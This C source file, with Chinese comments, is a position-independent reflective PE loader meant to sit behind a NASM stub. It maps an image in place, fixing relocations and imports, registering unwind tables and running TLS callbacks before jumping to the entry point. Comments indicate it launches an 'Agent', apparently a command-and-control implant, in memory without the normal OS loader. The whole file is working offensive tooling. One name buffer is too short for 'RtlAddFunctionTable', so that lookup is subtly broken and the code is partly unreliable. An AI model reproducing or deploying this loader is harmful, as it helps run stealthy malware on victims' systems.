/*
 * 自有原地反射加载器（RDI, in-place reflective loader）
 * 适用前提：输入 PE 已经过 PE 重排，使每个节的 PointerToRawData == VirtualAddress，
 * 即文件字节布局 == 内存映像布局，因此可以直接在缓冲区原地修复重定位与导入表，无需二次拷贝。
 *
 * 编译为纯位置无关代码：不依赖任何全局变量、不直接调用任何导入函数；
 * LoadLibraryA / GetProcAddress 由前置 NASM 桩解析后作为参数传入。
 */
#include <windows.h>
#include <stdint.h>

typedef HMODULE (WINAPI *LoadLibFn)(LPCSTR);
typedef FARPROC (WINAPI *GetProcFn)(HMODULE, LPCSTR);
#ifdef _WIN64
typedef BOOLEAN (WINAPI *RtlAddFuncTableFn)(PRUNTIME_FUNCTION, DWORD, ULONG64);
#endif
typedef void (WINAPI *TlsCbFn)(PVOID, DWORD, PVOID);

static void write_cstr(char *dst, const char *src, unsigned n) {
    for (unsigned i = 0; i < n; i++) dst[i] = src[i];
}

int loader_main(unsigned char *img, LoadLibFn pLoadLib, GetProcFn pGetProc) {
    if (!img || !pLoadLib || !pGetProc) return -1;
    if (img[0] != 'M' || img[1] != 'Z') return -2;

    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)img;
    if ((unsigned long)dos->e_lfanew > 0x100000) return -2;
    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(img + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return -3;

    unsigned char *state = img + 0x20;
    if (*state == 2 || *state == 3) {
        return 0; /* 已初始化过，避免重复启动 Agent */
    }

    uintptr_t actualBase = (uintptr_t)img;
    uintptr_t prefBase = (uintptr_t)nt->OptionalHeader.ImageBase;
    ptrdiff_t delta = (ptrdiff_t)(actualBase - prefBase);

    /* 1. 基址重定位（BASERELOC） */
    DWORD relRva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress;
    DWORD relSz  = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size;
    if (delta != 0 && relRva && relSz) {
        unsigned char *p = img + relRva;
        unsigned char *end = p + relSz;
        while (p + sizeof(IMAGE_BASE_RELOCATION) <= end) {
            IMAGE_BASE_RELOCATION *blk = (IMAGE_BASE_RELOCATION *)p;
            if (blk->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION) || p + blk->SizeOfBlock > end) break;
            unsigned count = (blk->SizeOfBlock - (unsigned)sizeof(IMAGE_BASE_RELOCATION)) / 2;
            unsigned short *ent = (unsigned short *)(blk + 1);
            for (unsigned i = 0; i < count; i++) {
                unsigned type = ent[i] >> 12;
                unsigned off  = ent[i] & 0x0fff;
                unsigned char *target = img + blk->VirtualAddress + off;
                if (type == IMAGE_REL_BASED_HIGHLOW) {
                    *(uint32_t *)target = (uint32_t)(*(uint32_t *)target + (uint32_t)delta);
                }
#ifdef _WIN64
                else if (type == IMAGE_REL_BASED_DIR64) {
                    *(uint64_t *)target = (uint64_t)(*(uint64_t *)target + (uint64_t)delta);
                }
#endif
            }
            p += blk->SizeOfBlock;
        }
    }

    /* 2. 导入表（IAT 修复） */
    DWORD impRva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress;
    if (impRva) {
        IMAGE_IMPORT_DESCRIPTOR *desc = (IMAGE_IMPORT_DESCRIPTOR *)(img + impRva);
        for (; desc->Name != 0; desc++) {
            const char *dllName = (const char *)(img + desc->Name);
            HMODULE hm = pLoadLib(dllName);
            if (!hm) return -4;
            IMAGE_THUNK_DATA *ft = (IMAGE_THUNK_DATA *)(img + desc->FirstThunk);
            IMAGE_THUNK_DATA *oft = desc->OriginalFirstThunk
                ? (IMAGE_THUNK_DATA *)(img + desc->OriginalFirstThunk) : ft;
            for (unsigned i = 0; oft[i].u1.Function != 0; i++) {
                uintptr_t val;
                if (IMAGE_SNAP_BY_ORDINAL(oft[i].u1.Ordinal)) {
                    val = (uintptr_t)pGetProc(hm, (LPCSTR)(uintptr_t)IMAGE_ORDINAL(oft[i].u1.Ordinal));
                } else {
                    IMAGE_IMPORT_BY_NAME *ibn = (IMAGE_IMPORT_BY_NAME *)(img + oft[i].u1.AddressOfData);
                    val = (uintptr_t)pGetProc(hm, (LPCSTR)ibn->Name);
                }
                if (!val) return -5;
                ft[i].u1.Function = val;
            }
        }
    }

    /* 3. 注册 SEH 异常展开表（仅 x64 有 .pdata，Go runtime 在反射映射下需要） */
#ifdef _WIN64
    DWORD pdataRva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION].VirtualAddress;
    DWORD pdataSz  = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION].Size;
    if (pdataRva && pdataSz) {
        char ntdllName[10];
        write_cstr(ntdllName, "ntdll.dll", 10);
        HMODULE hNt = pLoadLib((LPCSTR)ntdllName);
        if (hNt) {
            char rtName[17];
            write_cstr(rtName, "RtlAddFunctionTable", 17);
            RtlAddFuncTableFn addFT = (RtlAddFuncTableFn)pGetProc(hNt, (LPCSTR)rtName);
            if (addFT) {
                addFT((PRUNTIME_FUNCTION)(img + pdataRva), pdataSz / (DWORD)sizeof(RUNTIME_FUNCTION), (ULONG64)actualBase);
            }
        }
    }
#endif

    /* 4. TLS 回调（DLL_PROCESS_ATTACH=1） */
    DWORD tlsRva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS].VirtualAddress;
    if (tlsRva) {
        IMAGE_TLS_DIRECTORY *tls = (IMAGE_TLS_DIRECTORY *)(img + tlsRva);
        uintptr_t cbArr = (uintptr_t)tls->AddressOfCallBacks;
        if (cbArr) {
            for (uintptr_t *cp = (uintptr_t *)cbArr; *cp; cp++) {
                TlsCbFn cb = (TlsCbFn)(*cp);
                cb(img, DLL_PROCESS_ATTACH, NULL);
            }
        }
    }

    DWORD entryRva = nt->OptionalHeader.AddressOfEntryPoint;
    if (!entryRva) return -6;
    unsigned char *entry = img + entryRva;
    *state = 1;
    *state = 2;
    if (nt->FileHeader.Characteristics & IMAGE_FILE_DLL) {
        typedef BOOL (WINAPI *DllEntryFn)(HINSTANCE, DWORD, LPVOID);
        ((DllEntryFn)entry)((HINSTANCE)img, DLL_PROCESS_ATTACH, NULL);
    } else {
        typedef void (WINAPI *ExeEntryFn)(void);
        ((ExeEntryFn)entry)();
    }
    return 0;
}
